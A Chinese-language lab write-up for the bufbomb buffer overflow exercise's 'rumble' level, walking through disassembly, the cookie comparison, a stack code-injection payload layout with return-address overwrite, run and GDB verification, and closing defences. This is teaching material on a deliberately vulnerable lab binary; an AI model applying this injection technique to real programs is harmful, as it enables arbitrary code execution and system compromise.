# rumble（扩展）字符串长度和容量为什么不同？

[实验五](../实验五.pdf)的扩展题 rumble 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 3。原题要给 `rumble(char *str)` 传入一个字符串参数，使 `eval2equal(str, cookie)` 返回真。这需要在栈上放两样东西：准备参数的机器码，以及 `str` 指向的字符序列。下面的地址、寄存器和运行结果来自 2026-12-26 在 SSH 服务器上对 `materials/bufbomb`（userid `20241003223`，cookie `0x6a64d17e`）的复核。

## rumble 要比较的字符串是什么

```sh
objdump -M att --no-show-raw-insn --disassemble=rumble materials/bufbomb
```

```asm
08049514 <rumble>:
 8049514: push   %ebp
 8049515: mov    %esp,%ebp
 8049517: sub    $0x8,%esp
 804951a: mov    0x804d1a0,%eax
 804951f: sub    $0x8,%esp
 8049522: push   %eax
 8049523: push   0x8(%ebp)
 8049526: call   80494ae <eval2equal>
 804952b: add    $0x10,%esp
 804952e: test   %eax,%eax
 8049530: je     8049554 <rumble+0x40>
 8049532: sub    $0x8,%esp
 8049535: push   0x8(%ebp)
 8049538: push   $0x804b0e8
 804953d: call   8049060 <printf@plt>
 8049542: add    $0x10,%esp
 8049545: sub    $0xc,%esp
 8049548: push   $0x3
 804954a: call   8049dbb <validate>
 804954f: add    $0x10,%esp
 8049552: jmp    8049567 <rumble+0x53>
 8049554: sub    $0x8,%esp
 8049557: push   0x8(%ebp)
 804955a: push   $0x804b10c
 804955f: call   8049060 <printf@plt>
 8049564: add    $0x10,%esp
 8049567: sub    $0xc,%esp
 804956a: push   $0x0
 804956c: call   8049130 <exit@plt>
```

`rumble` 用 `0x8(%ebp)` 指向的字符串和 `0x804d1a0` 处的 cookie 调用 `eval2equal`。返回非零时打印 `0x804b0e8` 处的 `"Rumble!: You called rumble(\"%s\")\n"` 并调用 `validate(3)`；返回零时打印 `0x804b10c` 处的 `"Misfire: You called rumble(\"%s\")\n"`。两个分支最后都 `exit(0)`。

`eval2equal` 的完整逻辑是：

```sh
objdump -M att --no-show-raw-insn --disassemble=eval2equal materials/bufbomb
```

```asm
080494ae <eval2equal>:
 80494ae: push   %ebp
 80494af: mov    %esp,%ebp
 80494b1: sub    $0x48,%esp
 80494b4: call   8049230 <random@plt>
 80494b9: mov    %eax,%ecx
 80494bb: mov    $0x5397829d,%edx
 80494c0: mov    %ecx,%eax
 80494c2: imul   %edx
 80494c4: sar    $0x4,%edx
 80494c7: mov    %ecx,%eax
 80494c9: sar    $0x1f,%eax
 80494cc: sub    %eax,%edx
 80494ce: mov    %edx,%eax
 80494d0: imul   $0x31,%eax,%eax
 80494d3: sub    %eax,%ecx
 80494d5: mov    %ecx,%eax
 80494d7: mov    %eax,%edx
 80494d9: lea    -0x47(%ebp),%eax
 80494dc: add    %edx,%eax
 80494de: mov    %eax,-0xc(%ebp)
 80494e1: sub    $0x4,%esp
 80494e4: push   0xc(%ebp)
 80494e7: push   $0x804b0e3
 80494ec: push   -0xc(%ebp)
 80494ef: call   8049200 <sprintf@plt>
 80494f4: add    $0x10,%esp
 80494f7: sub    $0x4,%esp
 80494fa: push   $0x9
 80494fc: push   -0xc(%ebp)
 80494ff: push   0x8(%ebp)
 8049502: call   80490b0 <memcmp@plt>
 8049507: add    $0x10,%esp
 804950a: test   %eax,%eax
 804950c: sete   %al
 804950f: movzbl %al,%eax
 8049512: leave
 8049513: ret
```

`random()` 的返回值经过乘法、移位和 `imul $0x31` 之后减去乘积，得到它除以 49 的余数；这个余数决定格式化串写到 `-0x47(%ebp)` 起第几个字节。`sprintf` 用 `0xc(%ebp)` 的 cookie 和 `0x804b0e3` 处的格式 `"%.8X"` 生成字符串，再用 `memcmp(0x8(%ebp), -0xc(%ebp), 9)` 与传入的字符串比较 9 个字节。`%.8X` 的效果是 8 位大写十六进制、不足补零、不带 `0x` 前缀；比较的第 9 字节是结尾零。因此本次应传入：

```text
6A64D17E
```

小写十六进制 `6a64d17e` 或没有补零的写法都不符合 `%.8X` 的输出。

## 先执行代码，再由代码传参数

仍然先利用 getbuf 的 107 字节偏移覆盖返回地址；这次返回地址写缓冲区首地址 `0x55683359`，让处理器执行放在缓冲区里的指令。缓冲区里的代码（前 16 个字节）做三件事：

```text
push 0x556833b1      # 字符串地址：0x55683359 + 88
push 0                # 占位的 rumble 返回地址
push 0x08049514       # rumble 入口
ret
```

执行过程是这样的：`getbuf` 的 `ret` 跳到 `0x55683359` 后，`%esp` 指向 `getbuf` 调用者的旧栈帧上方。三条 `push` 依次把字符串地址、0 和 `rumble` 的入口压栈，`ret` 把 `rumble` 的入口弹进 `%eip`，此时 `%esp` 正指向那个 0。`rumble` 的序言压入旧 `%ebp` 并 `mov %esp,%ebp` 后，`0x8(%ebp)` 正好是第一个 `push` 的 0x556833b1，也就是字符串首地址；0 则是 `rumble` 的返回地址槽，因为 `rumble` 最后调用 `exit(0)`，这个槽用不到。

整个输入仍是 111 字节：偏移 0–15 是机器码，16–87 是 `0x90`（NOP），偏移 88–96 是 `6A64D17E\0` 共 9 字节，97–106 仍是 NOP，107–110 是返回地址 `59 33 68 55`。这里的 88 不是任意选的。**把字符串放在偏移 32 时，`eval2equal` 仍能返回真、`validate` 也打印了 `VALID`，但随后 `printf` 的栈帧把字符串覆盖成了乱码**，终端上不再是 `Rumble!: You called rumble("6A64D17E")`。本次复核把字符串改到偏移 88，`0x556833b1` 的内容一直保持到打印完成，消息才与题面要求一致。这个位置与编译器生成的栈使用方式有关，换编译器或选项后应重新检查。

## 用原程序验证

```sh
cd labs/lab05
make -B build/t04-rumble.hex
materials/hex2raw < build/t04-rumble.hex > /tmp/lab05-rumble.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-rumble.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Rumble!: You called rumble("6A64D17E")
VALID
NICE JOB!
exit=0
```

注意消息里的字符串是大写 `6A64D17E`，且 `VALID` 后面的 `NICE JOB!` 也出现；只看 `VALID` 不够，因为旧位置的输入也能让 `validate(3)` 被调用，但打印出来的字符串不对。

## 在 GDB 中核对字符串和返回值

`0x8049526` 是 `call eval2equal`，`0x804952e` 是它返回后的下一条指令。停在这两处并读取传给函数的字符串：

```gdb
set pagination off
break *0x8049526
break *0x804952e
run -u 20241003223 < /tmp/lab05-rumble.raw
x/wx $esp
x/s *(char**)$esp
x/16bx *(char**)$esp
continue
p $eax
x/s *(char**)($ebp+8)
continue
```

这次运行的关键输出：

```text
Breakpoint 1, 0x08049526 in rumble ()
0x556833a4 <_reserved+1033124>:	0x556833b1
0x556833b1 <_reserved+1033137>:	"6A64D17E"
0x556833b1 <_reserved+1033137>:	0x36	0x41	0x36	0x34	0x44	0x31	0x37	0x45
0x556833b9 <_reserved+1033145>:	0x00	0x90	0x90	0x90	0x90	0x90	0x90	0x00
Breakpoint 2, 0x0804952e in rumble ()
$1 = 1
0x556833b1 <_reserved+1033137>:	"6A64D17E"
```

第一处断点在 `call` 指令之前，`$esp` 的最上方是刚压入的第一个实参 `0x556833b1`，`x/s` 显示字符串内容，`x/16bx` 显示第 9 个字节是零。第二处断点处 `%eax = 1`，说明 `eval2equal` 的两个参数相等；此时从 `0x8(%ebp)` 再读一次字符串仍是 `6A64D17E`。继续运行后 `printf` 打印正确消息，随后 `validate(3)` 输出 `VALID`。

## 长度、容量和终止零

这里“字符串内容”依赖零字节终止：`rumble` 的 `%s` 以及 `eval2equal` 的 `memcmp` 都读到 `6A64D17E` 后面的 0 才结束。`eval2equal` 的比较长度固定为 9，正好是 8 个字符加 1 个结束零；少写这个零或者把它后面的字节改成非零，`memcmp` 和 `%s` 的结果都会变。这也解释了为什么“长度”与“分配了多大的缓冲区”是不同概念：长度是到第一个零为止的字节数，容量是缓冲区可以容纳的空间；本题的缓冲区有 103 字节，但字符串部分只占 9 字节。越界攻击根本不需要用到这 103 字节的容量检查，因为 `getbuf` 调用的 `Gets` 不受容量限制。

## 这一关的防御

根因仍然是 `getbuf` 的无边界复制，让返回地址能指向栈上的机器码；同时 `launcher` 的 `mmap` 给了这块内存 `PROT_EXEC`（GDB 的 `info proc mappings` 显示 `0x55587000`–`0x55687000` 为 `rwxp`），所以注入的代码能运行。用 `fgets` 并检查长度可直接阻止溢出；撤销 mmap 的可执行权限会阻止执行栈上的机器码；栈金丝雀、PIE、ASLR 则会分别增加改写返回地址和猜中地址的难度。`eval2equal` 自己也做了字符串比较，但它只能在控制流到达 `rumble` 之后检查参数；若 `getbuf` 能任意改栈，这个检查之外还有更多可被利用的入口。`%.8X` 是格式转换，不检查输入的长度或来源；参数验证和内存边界检查是两件不同的事。

[源码](make_payload.py) · [配套的简短说明](../details/t04-rumble.md) · [上题](../t03-bang/README.md) · [实验目录](../README.md)
